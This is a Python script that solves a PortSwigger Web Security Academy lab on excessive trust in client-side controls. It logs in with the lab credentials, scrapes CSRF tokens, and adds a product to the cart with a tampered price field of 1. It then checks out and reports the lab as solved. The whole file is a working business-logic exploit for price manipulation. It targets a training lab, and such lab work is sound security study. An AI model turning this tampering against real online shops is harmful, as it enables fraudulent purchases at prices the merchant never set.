# python business_logic_solution_1.py -t https://0a210034036bc0fb82d26f4b0027009c.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time


class BusinessLogicExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        self.original_session = None
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None 

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)
        
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def add_to_cart(self, follow_redirects=False):
        add_to_cart_url = f"{self.url}/cart"
        
        data = {
            "productId": 1,
            "redir": "PRODUCT",
            "quantity": 1,
            "price": 1
        }
        
        res = self.session.post(add_to_cart_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /cart → {res.status_code}")
        
        return res

    def get_cart(self, follow_redirects=False):
        get_cart_url = f"{self.url}/cart"
        
        res = self.session.get(get_cart_url, follow_redirects=follow_redirects)
        print(f"[*] GET /cart → {res.status_code}")
        
        return res

    def check_out(self, follow_redirects=False):
        res_get_cart = self.get_cart()

        match = re.findall(r"(?<=name\=\"csrf\"\svalue=\").*(?=\")", res_get_cart.text)
        if not match[-1]:
            print(f"[-] Get csrf_token failed")
            return
        csrf_token = match[-1]

        check_out_url = f"{self.url}/cart/checkout"

        data = {
            "csrf": csrf_token
        }
        
        res = self.session.post(check_out_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /cart/checkout → {res.status_code}")
        
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: Excessive trust in client-side controls")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = BusinessLogicExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )
    
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(
        username=exploit_bot.username,
        password=exploit_bot.password,
        follow_redirects=False
    )
    
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    res_add_to_cart = exploit_bot.add_to_cart()

    if res_add_to_cart.status_code != 302:
        print(f"[-] Add to cart failed: {res.status_code}")
        return

    res_check_out = exploit_bot.check_out(follow_redirects=True)
    if "Congratulations, you solved the lab!" in res_check_out.text:
        print(f"[*] Solved lab!")


if __name__ == "__main__":
    main()